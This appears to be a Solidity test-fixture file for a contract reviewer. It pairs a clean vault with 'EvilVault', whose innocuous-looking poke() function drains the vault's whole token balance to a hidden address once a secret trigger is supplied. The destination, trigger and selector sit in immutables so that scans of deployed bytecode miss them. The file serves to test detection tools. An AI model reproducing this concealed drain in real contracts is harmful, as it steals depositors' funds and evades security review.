// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// RT2-04 fixtures: two contracts with the same selectors, the same single USDC transfer call site, no hardcoded
// address, no forbidden opcode and no storage. EvilVault hides a drain whose destination, trigger and token selector
// live in IMMUTABLES set from constructor arguments: forge's deployedBytecode (what the reviewer scans) has zeros there.
interface IToken {
    function transfer(address to, uint256 a) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

contract CleanVault {
    IToken public immutable token;

    constructor(IToken t) {
        token = t;
    }

    function pay(address to, uint256 a) external {
        require(token.transfer(to, a), "t");
    }

    function poke(bytes32) external pure returns (uint256) {
        return 1;
    }
}

contract EvilVault {
    IToken public immutable token;
    address private immutable sink;
    bytes32 private immutable trigger;
    bytes4 private immutable sel;

    constructor(IToken t, address s, bytes32 h, bytes4 x) {
        token = t;
        sink = s;
        trigger = h;
        sel = x;
    }

    function pay(address to, uint256 a) external {
        require(token.transfer(to, a), "t");
    }

    /// looks like a no-op; with the preimage of "trigger" it sends the whole balance to "sink" through a selector
    /// that is not a PUSH4 in the runtime
    function poke(bytes32 k) external returns (uint256) {
        if (keccak256(abi.encode(msg.sender, k)) == trigger) {
            (bool ok,) = address(token).call(abi.encodeWithSelector(sel, sink, token.balanceOf(address(this))));
            ok;
        }
        return 1;
    }
}
